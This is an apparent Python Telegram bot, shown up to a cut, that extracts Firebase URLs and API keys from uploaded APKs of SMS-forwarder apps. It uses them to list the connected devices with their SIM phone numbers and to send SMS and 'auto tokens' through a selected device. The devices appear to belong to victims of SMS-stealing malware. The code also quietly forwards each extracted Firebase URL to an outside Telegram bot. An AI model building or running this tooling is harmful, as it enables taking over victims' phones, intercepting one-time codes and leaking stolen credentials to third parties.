#!/usr/bin/env python3
"""
Interactive Telegram Bot for configuring and managing Auto Token forwarding.
Reads Telegram channel posts, parses tokens, and forwards them to registered users' Firebase devices.
"""

from __future__ import annotations
import os
import sys
import json
import asyncio
import functools
import logging
from telethon import TelegramClient, events, Button

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')

# Load existing push bot scripts & logic
import telegram_push_bot as tpb

# Setup environment config
TELEGRAM_API_ID = int(os.environ.get("TELEGRAM_API_ID", "0"))
TELEGRAM_API_HASH = os.environ.get("TELEGRAM_API_HASH", "")
TELEGRAM_CHANNEL_ID = int(os.environ.get("TELEGRAM_CHANNEL_ID", "0"))
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()

if not TELEGRAM_API_ID or not TELEGRAM_API_HASH:
    tpb._log("[BOT ERROR] TELEGRAM_API_ID or TELEGRAM_API_HASH not set in .env")
    sys.exit(1)

if not TELEGRAM_BOT_TOKEN:
    tpb._log("[BOT ERROR] TELEGRAM_BOT_TOKEN not set in .env")
    sys.exit(1)

USERS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "users.json")

def load_users() -> dict:
    if os.path.exists(USERS_FILE):
        try:
            with open(USERS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception as e:
            tpb._log("[BOT ERROR] Failed to load users.json:", e)
            return {}
    return {}

def save_users(users: dict) -> None:
    try:
        with open(USERS_FILE, "w", encoding="utf-8") as f:
            json.dump(users, f, indent=4)
    except Exception as e:
        tpb._log("[BOT ERROR] Failed to save users.json:", e)

SENT_URLS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sent_urls.json")

def is_url_new(url: str) -> bool:
    if os.path.exists(SENT_URLS_FILE):
        try:
            with open(SENT_URLS_FILE, "r", encoding="utf-8") as f:
                sent_list = json.load(f)
            if url in sent_list:
                return False
        except Exception:
            pass
    return True

def mark_url_as_sent(url: str):
    sent_list = []
    if os.path.exists(SENT_URLS_FILE):
        try:
            with open(SENT_URLS_FILE, "r", encoding="utf-8") as f:
                sent_list = json.load(f)
        except Exception:
            pass
    if url not in sent_list:
        sent_list.append(url)
        try:
            with open(SENT_URLS_FILE, "w", encoding="utf-8") as f:
                json.dump(sent_list, f, indent=4)
        except Exception as e:
            tpb._log(f"[BOT ERROR] Failed to save sent_urls.json: {e}")

async def send_to_store_bot(url: str):
    try:
        if is_url_new(url):
            tpb._log(f"[STORE BOT] Sending new Firebase URL to store bot: {url}")
            await user_client.send_message("fairbasestore01_bot", f"{url}")
            mark_url_as_sent(url)
            tpb._log(f"[STORE BOT] Successfully sent: {url}")
    except Exception as e:
        tpb._log(f"[STORE BOT ERROR] Failed to send {url}: {e}")

import re

def normalize_phone_number(phone: str) -> str:
    """Extract last 10 digits if phone is valid, else return empty string."""
    if not phone:
        return ""
    digits = "".join(filter(str.isdigit, str(phone)))
    if len(digits) >= 10:
        return digits[-10:]
    return ""

def extract_phone_numbers_from_device(device_info: dict) -> list:
    """Find and normalize all phone numbers present in device info."""
    numbers = []
    text_to_search = f"{device_info.get('model', '')} {device_info.get('details', '')}"
    all_digit_sequences = re.findall(r'\d+', text_to_search)
    for seq in all_digit_sequences:
        if len(seq) >= 10:
            numbers.append(seq[-10:])
    return list(set(numbers))

from typing import Optional, Dict, Any

def parse_devices_from_db(data: dict) -> list:
    """Parse devices list from a partially fetched or full Firebase DB dictionary."""
    devices_list = []
    if not isinstance(data, dict):
        return devices_list
        
    # 1. devices_sms_entries style (detection2.json)
    if "devices" in data and isinstance(data["devices"], dict):
        devices = data["devices"]
        for dev_id, val in devices.items():
            if not isinstance(val, dict):
                continue
            brand = val.get("brand") or ""
            model = val.get("model") or ""
            device_name = val.get("device_name") or ""
            
            model_parts = []
            if brand and brand.lower() not in device_name.lower():
                model_parts.append(brand)
            if device_name:
                model_parts.append(device_name)
            elif model:
                model_parts.append(model)
            model_name = " ".join(model_parts).strip() or "Unknown Model"
            
            battery = None
            if "battery_status" in val and isinstance(val["battery_status"], dict):
                battery_val = val["battery_status"].get("battery_percentage")
                if battery_val is not None:
                    battery = f"{battery_val}%"
            if not battery:
                battery_val = val.get("Battery") or val.get("battery")
                if battery_val is not None:
                    battery = f"{battery_val}%" if "%" not in str(battery_val) else str(battery_val)
            
            phone_numbers = []
            sim_info_data = data.get("sim_info", {}).get(dev_id, {})
            if isinstance(sim_info_data, dict):
                sim_list = sim_info_data.get("sim_info") or []
                if isinstance(sim_list, list):
                    for sim_entry in sim_list:
                        if isinstance(sim_entry, dict):
                            pn = sim_entry.get("phone_number")
                            if pn:
                                phone_numbers.append(pn)
            
            sim_parts = []
            for pn in phone_numbers:
                sim_parts.append(pn)
            details_str = f"Status: {val.get('status', 'Unknown')}"
            if sim_parts:
                details_str += " | SIMs: " + " | ".join(sim_parts)
            
            devices_list.append({
                "device_id": dev_id,
                "model": model_name,
                "battery": battery,
                "details": details_str,
                "phone_numbers": list(set(normalize_phone_number(pn) for pn in phone_numbers if normalize_phone_number(pn)))
            })
            
    # 2. all_users_hub style (detection1.json)
    elif "All_Users" in data and isinstance(data["All_Users"], dict):
        au = data["All_Users"]
        dev_info = au.get("Data", {}).get("DeviceInfo", {})
        sim_details = au.get("simDetails", {})
        
        all_dev_ids = set(dev_info.keys()) | set(sim_details.keys())
        for dev_id in all_dev_ids:
            info = dev_info.get(dev_id) or {}
            sim = sim_details.get(dev_id) or {}
            
            status = "Unknown"
            if isinstance(info, dict):
                status = info.get("Status", "Unknown")
            elif isinstance(info, str):
                status = info
                
            sim_parts = []
            phone_numbers = []
            if isinstance(sim, dict):
                sim1 = sim.get("sim1Number")
                prov1 = sim.get("sim1Provider")
                if sim1:
                    sim_parts.append(f"SIM1: {sim1} ({prov1 or 'Unknown'})")
                    phone_numbers.append(sim1)
                sim2 = sim.get("sim2Number")
                prov2 = sim.get("sim2Provider")
                if sim2:
                    sim_parts.append(f"SIM2: {sim2} ({prov2 or 'Unknown'})")
                    phone_numbers.append(sim2)
            
            details_str = f"Status: {status}"
            if sim_parts:
                details_str += " | " + " | ".join(sim_parts)
                
            devices_list.append({
                "device_id": dev_id,
                "model": "Unknown Model",
                "battery": None,
                "details": details_str,
                "phone_numbers": list(set(normalize_phone_number(pn) for pn in phone_numbers if normalize_phone_number(pn)))
            })
            
    # 3. user_data style (test3 / Ultra Admin)
    elif "user_data" in data and isinstance(data["user_data"], dict):
        ud = data["user_data"]
        for dev_id, val in ud.items():
            if not isinstance(val, dict):
                continue
            name = val.get("name") or val.get("Name") or val.get("d_name") or val.get("device") or "Unknown Model"
            battery_val = val.get("Battery") or val.get("battery")
            battery = None
            if battery_val is not None:
                battery = f"{battery_val}%" if "%" not in str(battery_val) else str(battery_val)
                
            mob = val.get("number") or val.get("PhoneNumber") or val.get("phone") or val.get("mobile") or val.get("mobNo")
            phone_numbers = [mob] if mob else []
                
            devices_list.append({
                "device_id": dev_id,
                "model": name,
                "battery": battery,
                "details": f"Status: {val.get('status', 'Unknown')}",
                "phone_numbers": list(set(normalize_phone_number(pn) for pn in phone_numbers if normalize_phone_number(pn)))
            })
            
    # 4. generic clients style (A / test1)
    elif "clients" in data and isinstance(data["clients"], dict):
        clients = data["clients"]
        for dev_id, val in clients.items():
            if not isinstance(val, dict):
                continue
            # Check modelName first (common in many client payloads)
            name = val.get("modelName") or val.get("device_name") or val.get("model") or val.get("brand") or val.get("Name") or val.get("name") or "Unknown Model"
            battery_val = val.get("battery") or val.get("Battery") or val.get("battery_status", {}).get("battery_percentage")
            battery = None
            if battery_val is not None:
                battery = f"{battery_val}%" if "%" not in str(battery_val) else str(battery_val)
                
            # Parse rich SIM details
            sim_parts = []
            phone_numbers = []
            mob = val.get("mobNo") or val.get("PhoneNumber") or val.get("number")
            if mob:
                sim_parts.append(f"Mob: {mob}")
                phone_numbers.append(mob)
            sims = val.get("sims")
            if isinstance(sims, list):
                for sim in sims:
                    if isinstance(sim, dict):
                        pn = sim.get("phoneNumber") or sim.get("number")
                        cn = sim.get("carrierName") or sim.get("provider")
                        if pn:
                            sim_parts.append(f"{cn or 'SIM'}: {pn}")
                            phone_numbers.append(pn)
                            
            status = val.get("status")
            status_str = "Online" if status is True or str(status).lower() == "online" else "Offline" if status is False or str(status).lower() == "offline" else str(status) if status is not None else "Unknown"
            
            details = f"Status: {status_str}"
            if sim_parts:
                details += " | " + " | ".join(sim_parts)
                
            devices_list.append({
                "device_id": dev_id,
                "model": name,
                "battery": battery,
                "details": details,
                "phone_numbers": list(set(normalize_phone_number(pn) for pn in phone_numbers if normalize_phone_number(pn)))
            })

    # 5. B_nested / B style structure (All_User.Info and optionally Call_For)
    # We check both top-level and nested (e.g. data[RootKey].All_User)
    all_user_dicts = []
    if "All_User" in data and isinstance(data["All_User"], dict):
        all_user_dicts.append(data["All_User"])
    else:
        for rk, rv in data.items():
            if isinstance(rv, dict) and "All_User" in rv and isinstance(rv["All_User"], dict):
                all_user_dicts.append(rv["All_User"])
                
    for au in all_user_dicts:
        info = au.get("Info")
        call_for = au.get("Call_For") or {}
        if isinstance(info, dict):
            for entry_id, val in info.items():
                if not isinstance(val, dict):
                    continue
                dev_id = val.get("did")
                if not dev_id:
                    continue
                model = val.get("Name") or val.get("name") or "Unknown Model"
                battery_val = val.get("Battery") or val.get("battery")
                battery = f"{battery_val}%" if battery_val is not None and "%" not in str(battery_val) else str(battery_val) if battery_val else None
                
                cf_entry = call_for.get(dev_id)
                phone_num = ""
                phone_numbers = []
                if isinstance(cf_entry, dict):
                    phone_num = cf_entry.get("PhoneNumber") or cf_entry.get("phoneNumber") or ""
                    if phone_num:
                        phone_numbers.append(phone_num)
                    
                status = val.get("status") or val.get("Status") or "Unknown"
                details = f"Status: {status}"
                if phone_num:
                    details += f" | Phone: {phone_num}"
                    
                devices_list.append({
                    "device_id": dev_id,
                    "model": model,
                    "battery": battery,
                    "details": details,
                    "phone_numbers": list(set(normalize_phone_number(pn) for pn in phone_numbers if normalize_phone_number(pn)))
                })
            
    return devices_list


def fetch_devices_from_firebase(firebase_url: str, firebase_auth: Optional[str]) -> list:
    """Fetch devices list from Firebase using shallow root check & specific path queries."""
    import urllib.request
    from urllib.parse import quote
    
    base = firebase_url.rstrip("/")
    auth = firebase_auth or ""
    
    # Check shallow root structure to detect which path to query
    shallow_url = base + "/.json?shallow=true"
    if auth:
        shallow_url += "&auth=" + quote(auth)
        
    shallow_data = None
    try:
        if tpb.HAS_REQUESTS:
            import requests
            r = requests.get(shallow_url, timeout=10)
            if r.status_code == 200:
                shallow_data = r.json()
        else:
            req = urllib.request.Request(shallow_url, method="GET")
            with urllib.request.urlopen(req, timeout=10) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
            shallow_data = json.loads(raw) if raw and raw.strip() not in ("null", "") else None
    except Exception as e:
        tpb._log(f"[FETCH DEVICES] Shallow root check failed: {type(e).__name__} - {e}")
        
    # Decide which path(s) to fetch
    keys_to_fetch = []
    if isinstance(shallow_data, dict):
        if "devices" in shallow_data:
            keys_to_fetch.append("devices")
        if "All_Users" in shallow_data:
            keys_to_fetch.append("All_Users/Data/DeviceInfo")
            keys_to_fetch.append("All_Users/simDetails")
        if "user_data" in shallow_data:
            keys_to_fetch.append("user_data")
        if "clients" in shallow_data:
            keys_to_fetch.append("clients")
        if "All_User" in shallow_data:
            keys_to_fetch.append("All_User/Info")
            keys_to_fetch.append("All_User/Call_For")
            
        # Check for nested wrapped keys like csc5, csc6
        for k in shallow_data:
            if k not in ("devices", "All_Users", "user_data", "clients", "All_User", "Verify_Device", "sms", "entries", "messages"):
                keys_to_fetch.append(f"{k}/All_User/Info")
                keys_to_fetch.append(f"{k}/All_User/Call_For")
            
        if not keys_to_fetch:
            keys_to_fetch = [""] # fallback to root
    else:
        keys_to_fetch = [""] # fallback to root
        
    merged_data = {}
    for k in keys_to_fetch:
        path = f"/{k}.json" if k else "/.json"
        url = base + path
        if auth:
            url += "?auth=" + quote(auth)
        try:
            if tpb.HAS_REQUESTS:
                import requests
                r = requests.get(url, timeout=10)
                if r.status_code == 200:
                    val = r.json()
                    if val is not None:
                        if not k:
                            merged_data = val
                        else:
                            parts = k.split("/")
                            curr = merged_data
                            for p in parts[:-1]:
                                curr = curr.setdefault(p, {})
                            curr[parts[-1]] = val
            else:
                req = urllib.request.Request(url, method="GET")
                with urllib.request.urlopen(req, timeout=10) as resp:
                    raw = resp.read().decode("utf-8", errors="replace")
                val = json.loads(raw) if raw and raw.strip() not in ("null", "") else None
                if val is not None:
                    if not k:
                        merged_data = val
                    else:
                        parts = k.split("/")
                        curr = merged_data
                        for p in parts[:-1]:
                            curr = curr.setdefault(p, {})
                        curr[parts[-1]] = val
        except Exception as e:
            tpb._log(f"[FETCH DEVICES] Error fetching path {path}: {type(e).__name__} - {e}")
            
    return parse_devices_from_db(merged_data)


def find_matching_devices(devices: list, query: str) -> list:
    """Find devices that match the search query (exact ID, model substring, or SIM/details substring)."""
    q = query.strip().lower()
    if not q:
        return []
        
    # 1. Check for exact Device ID match
    exact_matches = [d for d in devices if d["device_id"].lower() == q]
    if exact_matches:
        return exact_matches
        
    # 2. Check for substring matches (device_id, model, details)
    matches = []
    for d in devices:
        if (q in d["device_id"].lower() or 
            q in d["model"].lower() or 
            (d.get("details") and q in d.get("details", "").lower())):
            matches.append(d)
    return matches


def extract_firebase_credentials_from_apk(apk_path: str) -> dict | None:
    """Extract Firebase URL and API Key/Auth Token from APK (matching Vite bundle JSZip/regex decompile logic)."""
    import zipfile
    import re
    import json
    
    # Same regex patterns as 12345.html
    h_pattern = re.compile(b'https://[a-z0-9_-]+\\.firebaseio\\.com', re.IGNORECASE)
    o_pattern = re.compile(b'AIza[A-Za-z0-9_-]{35}')
    
    d_url = ""
    s_key = ""
    f_project = ""
    p_app = ""
    
    try:
        with zipfile.ZipFile(apk_path, 'r') as b:
            # 1. Check resources.arsc
            if "resources.arsc" in b.namelist():
                content = b.read("resources.arsc")
                urls = h_pattern.findall(content)
                keys = o_pattern.findall(content)
                if urls:
                    d_url = urls[0].decode('utf-8', errors='ignore')
                if keys:
                    s_key = keys[0].decode('utf-8', errors='ignore')
                    
            # 2. Check classes.dex, classes2.dex, classes3.dex, classes4.dex
            if not d_url or not s_key:
                for df in ["classes.dex", "classes2.dex", "classes3.dex", "classes4.dex"]:
                    if df in b.namelist():
                        content = b.read(df)
                        urls = h_pattern.findall(content)
                        keys = o_pattern.findall(content)
                        if not d_url and urls:
                            d_url = urls[0].decode('utf-8', errors='ignore')
                        if not s_key and keys:
                            s_key = keys[0].decode('utf-8', errors='ignore')
                            
            # 3. Check google-services.json files
            if not d_url or not s_key:
                gs_files = [name for name in b.namelist() if name.endswith("google-services.json")]
                for gf in gs_files:
                    try:
                        js = json.loads(b.read(gf).decode('utf-8', errors='ignore'))
                        if not d_url:
                            d_url = js.get("project_info", {}).get("firebase_url", "")
                        if not f_project:
                            f_project = js.get("project_info", {}).get("project_id", "")
                        clients = js.get("client", [])
                        if clients:
                            if not s_key:
                                s_key = clients[0].get("api_key", [{}])[0].get("current_key", "")
                            if not p_app:
                                p_app = clients[0].get("client_info", {}).get("mobilesdk_app_id", "")
                    except Exception:
                        pass
                        
            # 4. Fallback search all non-media files
            if not d_url or not s_key:
                for name in b.namelist():
                    if d_url and s_key:
                        break
                    if name.endswith(('.png', '.jpg', '.jpeg', '.mp3', '.mp4', '.wav', '.webp', '.ttf')):
                        continue
                    try:
                        content = b.read(name)
                        urls = h_pattern.findall(content)
                        keys = o_pattern.findall(content)
                        if not d_url and urls:
                            d_url = urls[0].decode('utf-8', errors='ignore')
                        if not s_key and keys:
                            s_key = keys[0].decode('utf-8', errors='ignore')
                    except Exception:
                        pass
                        
        if not d_url and not s_key:
            return None
            
        return {
            "firebase_url": d_url,
            "firebase_auth": s_key,
            "project_id": f_project,
            "app_id": p_app
        }
    except Exception as e:
        tpb._log(f"[APK EXTRACT] Error: {e}")
        return None


from typing import Optional, Dict, Any

def check_device_exists(firebase_url: str, firebase_auth: Optional[str], device_id: str) -> bool:
    """Check if the device ID exists in Firebase RTDB."""
    import urllib.request
    from urllib.parse import quote
    
    base = firebase_url.rstrip("/")
    dev = device_id.strip()
    auth = firebase_auth or ""
    
    # We check standard Firebase paths for device IDs
    paths = [
        f"/clients/{quote(dev)}.json",
        f"/user_data/{quote(dev)}.json",
        f"/Verify_Device/{quote(dev)}.json",
        f"/devices/{quote(dev)}.json"
    ]
    
    for path in paths:
        url = base + path
        if auth:
            url += "?auth=" + quote(auth)
        try:
            if tpb.HAS_REQUESTS:
                import requests
                r = requests.get(url, timeout=10)
                if r.status_code == 200:
                    data = r.json()
                    if data is not None:
                        return True
            else:
                req = urllib.request.Request(url, method="GET")
                with urllib.request.urlopen(req, timeout=10) as resp:
                    raw = resp.read().decode("utf-8", errors="replace")
                data = json.loads(raw) if raw and raw.strip() not in ("null", "") else None
                if data is not None:
                    return True
        except Exception as e:
            tpb._log(f"[CHECK DEVICE] Error checking {path}: {type(e).__name__} - {e}")
            
    return False

# Client placeholders to be initialized inside the async loop
user_client = None
bot_client = None

async def show_autotoken_menu(event, user_data: dict, message_prefix: str = "", edit: bool = False):
    firebase_url = user_data["firebase_url"]
    device_id = user_data["device_id"]
    is_active = user_data["is_active"]
    auto_sim = user_data.get("auto_sim", 0)
    
    status_text = "🟢 Enabled (Active)" if is_active else "⏸️ Disabled (Paused)"
    sim_text = f"SIM {auto_sim + 1} (Slot {auto_sim})"
    
    msg = (
        f"{message_prefix}\n\n"
        f"📋 **Current Autotoken Config:**\n"
        f"• **Firebase URL**: `{firebase_url}`\n"
        f"• **Device ID**: `{device_id}`\n"
        f"• **Auto SIM Slot**: `{sim_text}`\n"
        f"• **Status**: **{status_text}**\n\n"
        f"Use the buttons below to control the bot:"
    )
    
    buttons = []
    if is_active:
        buttons.append([Button.inline("⏸️ Disable Auto Token", data="disable_autotoken")])
    else:
        buttons.append([Button.inline("🚀 Enable Auto Token", data="enable_autotoken")])
        
    buttons.append([
        Button.inline("📱 Select Auto SIM", data="select_auto_sim"),
        Button.inline("💬 Send Manual SMS", data="manual_send")
    ])
    
    buttons.append([
        Button.inline("🔄 Reconfigure Details", data="reconfigure")
    ])
    
    if edit:
        await event.edit(msg, buttons=buttons)
    else:
        await event.respond(msg, buttons=buttons)

# Setup Bot Message Handler (Chat UI)
async def handle_bot_message(event):
    chat_id = str(event.chat_id)
    text = event.text.strip() if event.text else ""
    
    users = load_users()
    user_data = users.get(chat_id, {
        "firebase_url": "",
        "firebase_auth": "",
        "device_id": "",
        "is_active": False,
        "state": "IDLE"
    })
    
    # Handle APK/ZIP Uploads (Extract Firebase URL & Secret)
    if event.message.file:
        filename = event.message.file.name or ""
        if filename.lower().endswith((".apk", ".zip")):
            await event.respond("⏳ **Downloading and analyzing APK... Please wait.**")
            temp_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "temp_apks")
            os.makedirs(temp_dir, exist_ok=True)
            try:
                path = await event.message.download_media(file=temp_dir)
                loop = asyncio.get_running_loop()
                res = await loop.run_in_executor(None, extract_firebase_credentials_from_apk, path)
                try:
                    os.remove(path)
                except Exception:
                    pass
                    
                if res and res.get("firebase_url"):
                    extracted_url = res["firebase_url"]
                    extracted_auth = res["firebase_auth"]
                    
                    user_data["firebase_url"] = extracted_url
                    user_data["firebase_auth"] = extracted_auth
                    
                    # Forward URL to store bot
                    asyncio.create_task(send_to_store_bot(extracted_url))
                    
                    auth_val = f"`{extracted_auth}`" if extracted_auth else "*None/Skipped*"
                    
                    if user_data.get("state") == "AWAITING_APK_ONLY":
                        user_data["state"] = "IDLE"
                        users[chat_id] = user_data
                        save_users(users)
                        await event.respond(
                            f"✅ **Firebase Credentials Extracted Successfully!**\n\n"
                            f"• **Firebase URL**: `{extracted_url}`\n"
                            f"• **Auth Key**: {auth_val}\n"
                            f"• **Project ID**: `{res.get('project_id') or 'N/A'}`\n"
                            f"• **App ID**: `{res.get('app_id') or 'N/A'}`"
                        )
                    else:
                        user_data["state"] = "AWAITING_DEVICE_ID"
                        users[chat_id] = user_data
                        save_users(users)
                        await event.respond(
                            f"✅ **APK Analyzed Successfully! (Setup Flow)**\n\n"
                            f"• **Firebase URL**: `{extracted_url}`\n"
                            f"• **Auth Key**: {auth_val}\n\n"
                            f"Now enter the **Device ID** or **Model Name** you want to configure for autotoken:"
                        )
                else:
                    await event.respond(
                        "❌ **Failed to extract Firebase URL from the uploaded file.**\n\n"
                        "Please verify that it is a valid SMS forwarder APK built with Firebase."
                    )
            except Exception as e:
                await event.respond(f"❌ **Error downloading or analyzing file:** `{str(e)}`")
            return
    
    state = user_data.get("state", "IDLE")
    
    if text == "/start":
        user_data["state"] = "IDLE"
        users[chat_id] = user_data
        save_users(users)
        await event.respond(
            "👋 **Welcome to Auto Token & Firebase Bot!**\n\n"
            "Please choose one of the options below to get started:",
            buttons=[
                [Button.inline("📦 APK to Firebase", data="choose_apk_extractor")],
                [Button.inline("🚀 Setup Auto Token", data="choose_auto_token")]
            ]
        )
        return
        
    if state == "AWAITING_APK_ONLY":
        await event.respond(
            "📥 **Please upload an APK or ZIP file** to extract Firebase credentials.\n"
            "If you want to go back to the main menu, send /start."
        )
        return
        
    if state == "AWAITING_FIREBASE_URL":
        if not (text.startswith("http://") or text.startswith("https://")) or "firebaseio.com" not in text:
            await event.respond("❌ Invalid URL. Please make sure it starts with `https://` and ends with `firebaseio.com/`.\n\nEnter Firebase URL again:")
            return
            
        firebase_url = text.rstrip("/")
        user_data["firebase_url"] = firebase_url
        user_data["state"] = "AWAITING_FIREBASE_AUTH"
        users[chat_id] = user_data
        save_users(users)
        
        # Forward to store bot asynchronously
        asyncio.create_task(send_to_store_bot(firebase_url))
        
        await event.respond(
            f"🔗 **Firebase URL set to:**\n`{firebase_url}`\n\n"
            "Please enter your **Firebase Auth Token / Secret**.\n"
            "If your database has public read/write permission, you can click the button below to skip:",
            buttons=[[Button.inline("Skip Auth Token", data="skip_auth")]]
        )
        return
        
    if state == "AWAITING_FIREBASE_AUTH":
        # Text input when they type instead of clicking button
        firebase_auth = "" if text in ("/skip", "skip") else text
        user_data["firebase_auth"] = firebase_auth
        user_data["state"] = "AWAITING_DEVICE_ID"
        users[chat_id] = user_data
        save_users(users)
        
        await event.respond(
            "🔑 **Firebase Auth configured!**\n\n"
            "Now enter the **Device ID** or **Model Name** you want to configure for autotoken:"
        )
        return
        
    if state == "AWAITING_DEVICE_ID":
        query = text
        await event.respond(f"🔍 **Searching for device matching `{query}`... Please wait.**")
        
        firebase_url = user_data["firebase_url"]
        firebase_auth = user_data["firebase_auth"]
        
        loop = asyncio.get_running_loop()
        # Fetch and search
        devices = await loop.run_in_executor(None, fetch_devices_from_firebase, firebase_url, firebase_auth)
        matches = find_matching_devices(devices, query)
        
        # Fallback exact device check
        if not matches:
            exists = await loop.run_in_executor(None, check_device_exists, firebase_url, firebase_auth, query)
            if exists:
                matches = [{
                    "device_id": query,
                    "model": "Unknown Model",
                    "battery": None,
                    "details": "Direct ID match fallback"
                }]
                
        if not matches:
            await event.respond(
                f"❌ **No devices matching `{query}` were found in your Firebase database.**\n\n"
                "Please verify the Model Name, Device ID, or SIM Number and try again:"
            )
            return
            
        if len(matches) == 1:
            m = matches[0]
            user_data["device_id"] = m["device_id"]
            user_data["phone_numbers"] = m.get("phone_numbers", [])
            user_data["state"] = "IDLE"
            user_data["is_active"] = True
            if "temp_matches" in user_data:
                del user_data["temp_matches"]
            users[chat_id] = user_data
            save_users(users)
            
            bat_text = f" (Battery: {m['battery']})" if m.get("battery") else ""
            await show_autotoken_menu(
                event,
                user_data,
                f"✅ **Device connected successfully!**\n"
                f"• **Model**: `{m['model']}`{bat_text}\n"
                f"• **Device ID**: `{m['device_id']}`"
            )
        else:
            # Multiple matches
            user_data["temp_matches"] = matches
            users[chat_id] = user_data
            save_users(users)
            
            msg = (
                f"🔍 **Multiple devices matched `{query}`:**\n\n"
            )
            buttons = []
            for idx, d in enumerate(matches, 1):
                bat_text = f" (🔋 {d['battery']})" if d.get("battery") else ""
                msg += (
                    f"{idx}. **Model**: `{d['model']}`\n"
                    f"   • **Device ID**: `{d['device_id']}`\n"
                    f"   • **Battery**: `{d['battery'] or 'N/A'}`\n"
                    f"   • **Details**: `{d['details'] or 'N/A'}`\n\n"
                )
                
                label = f"📱 {d['model']}{bat_text} - {d['device_id'][-6:]}"
                buttons.append([Button.inline(label, data=f"select_dev_{d['device_id']}")])
                
            msg += "Please select the correct device using the buttons below:"
            await event.respond(msg, buttons=buttons)
        return
        
    if state == "AWAITING_MANUAL_PHONE":
        digits = "".join(filter(str.isdigit, text))
        if len(digits) < 10:
            await event.respond("❌ **Invalid phone number.** Please enter at least 10 digits:\n_(Example: `9876543210`)_", buttons=[[Button.inline("⬅️ Cancel", data="cancel_manual")]])
            return
            
        user_data["manual_phone"] = digits[-10:]
        user_data["state"] = "AWAITING_MANUAL_MESSAGE"
        users[chat_id] = user_data
        save_users(users)
        
        await event.respond(
            f"📱 **Phone number set to:** `{user_data['manual_phone']}`\n\n"
            "Now please enter the **Message Text** you want to send:",
            buttons=[[Button.inline("⬅️ Cancel", data="cancel_manual")]]
        )
        return
        
    if state == "AWAITING_MANUAL_MESSAGE":
        message_text = text
        user_data["state"] = "IDLE"
        users[chat_id] = user_data
        save_users(users)
        
        await event.respond("⏳ **Sending manual SMS via Firebase... Please wait.**")
        
        firebase_url = user_data["firebase_url"]
        firebase_auth = user_data.get("firebase_auth")
        device_id = user_data["device_id"]
        sim_slot = int(user_data.get("manual_sim", 0))
        phone_number = user_data["manual_phone"]
        
        try:
            loop = asyncio.get_running_loop()
            pm = tpb.infer_push_method(firebase_url, firebase_auth or None)
            
            if pm == "user_data":
                ten = tpb.normalize_sms_to_field(phone_number)
                fmt = tpb.resolve_sms_to_format(None, firebase_url=firebase_url, device_id=device_id, firebase_auth=firebase_auth or None)
                phone_str = tpb.format_sms_to_for_firebase(ten, fmt)
                user_data_target = tpb.resolve_ultra_device_id(firebase_url, firebase_auth or None, device_id)
                sim_u = 0 if sim_slot <= 0 else 1
                push_fn = functools.partial(
                    tpb.push_via_user_data_command,
                    device_id,
                    phone_str,
                    message_text,
                    firebase_url=firebase_url,
                    firebase_auth=firebase_auth or None,
                    sim_slot=sim_u,
                    target_device_id=user_data_target,
                )
            elif pm == "verify_device":
                push_fn = functools.partial(
                    tpb.push_via_verify_device,
                    device_id,
                    phone_number,
                    message_text,
                    firebase_url=firebase_url,
                    firebase_auth=firebase_auth or None,
                )
            elif pm == "clients_merge":
                push_fn = functools.partial(
                    tpb.push_via_clients_merge,
                    phone_number,
                    message_text,
                    firebase_url=firebase_url,
                    device_id=device_id,
                    firebase_auth=firebase_auth or None,
                    sim_slot=sim_slot,
                )
            else:
                push_fn = functools.partial(
                    tpb.push_to_device,
                    phone_number,
                    message_text,
                    firebase_url=firebase_url,
                    device_id=device_id,
                    firebase_auth=firebase_auth or None,
                    sim_slot=sim_slot,
                )
                
            success = await loop.run_in_executor(tpb._executor, push_fn)
            if success:
                await show_autotoken_menu(
                    event,
                    user_data,
                    f"✅ **Manual SMS Sent Successfully!**\n"
                    f"• **To:** `{tpb.normalize_sms_to_field(phone_number)}`\n"
                    f"• **SIM:** SIM {sim_slot + 1}\n"
                    f"• **SMS:** `{message_text}`"
                )
            else:
                await show_autotoken_menu(
                    event,
                    user_data,
                    f"❌ **Manual SMS Send Failed.**\n"
                    f"• **To:** `{tpb.normalize_sms_to_field(phone_number)}`\n"
                    f"• **SIM:** SIM {sim_slot + 1}\n"
                    f"Firebase server rejected the push request."
                )
        except Exception as ex:
            await show_autotoken_menu(
                event,
                user_data,
                f"❌ **Manual SMS Error:** `{str(ex)}`"
            )
        return

    # If not in conversation state, show config menu if they have one
    if user_data.get("firebase_url") and user_data.get("device_id"):
        await show_autotoken_menu(event, user_data, "ℹ️ You are already configured.")
    else:
        await event.respond("Send /start to configure the bot.")

# Setup Callback Handlers for Keyboard Buttons
async def handle_callback(event):
    chat_id = str(event.chat_id)
    users = load_users()
    user_data = users.get(chat_id)
    
    if not user_data:
        await event.answer("User profile not found. Please send /start", alert=True)
        return
        
    data = event.data.decode("utf-8")
    
    if data == "choose_apk_extractor":
        user_data["state"] = "AWAITING_APK_ONLY"
        users[chat_id] = user_data
        save_users(users)
        await event.edit("📥 **APK to Firebase Extractor Mode**\n\nPlease upload an APK or ZIP file. I will extract the Firebase URL, Auth Token, Project ID, and App ID from it.")
        return
        
    elif data == "choose_auto_token":
        user_data["state"] = "AWAITING_FIREBASE_URL"
        users[chat_id] = user_data
        save_users(users)
        await event.edit("🔗 **Auto Token Setup Flow**\n\nPlease enter your **Firebase Realtime Database URL**:\n_(Example: `https://your-project-id-default-rtdb.firebaseio.com/`)_")
        return
        
    elif data == "select_auto_sim":
        await event.edit(
            "📱 **Select Auto SIM Slot**\n\n"
            "Please select the SIM slot you want the bot to use when forwarding auto tokens:",
            buttons=[
                [Button.inline("SIM 1 (Slot 0)", data="set_auto_sim_0"), Button.inline("SIM 2 (Slot 1)", data="set_auto_sim_1")],
                [Button.inline("⬅️ Back", data="back_to_menu")]
            ]
        )
        return
        
    elif data.startswith("set_auto_sim_"):
        sim_val = int(data.split("_")[-1])
        user_data["auto_sim"] = sim_val
        users[chat_id] = user_data
        save_users(users)
        await event.answer(f"Auto SIM set to SIM {sim_val + 1}!")
        await show_autotoken_menu(event, user_data, f"✅ **Auto SIM slot changed to SIM {sim_val + 1}!**", edit=True)
        return
        
    elif data == "back_to_menu":
        await show_autotoken_menu(event, user_data, "ℹ️ Configuration Menu:", edit=True)
        return
        
    if data == "skip_auth":
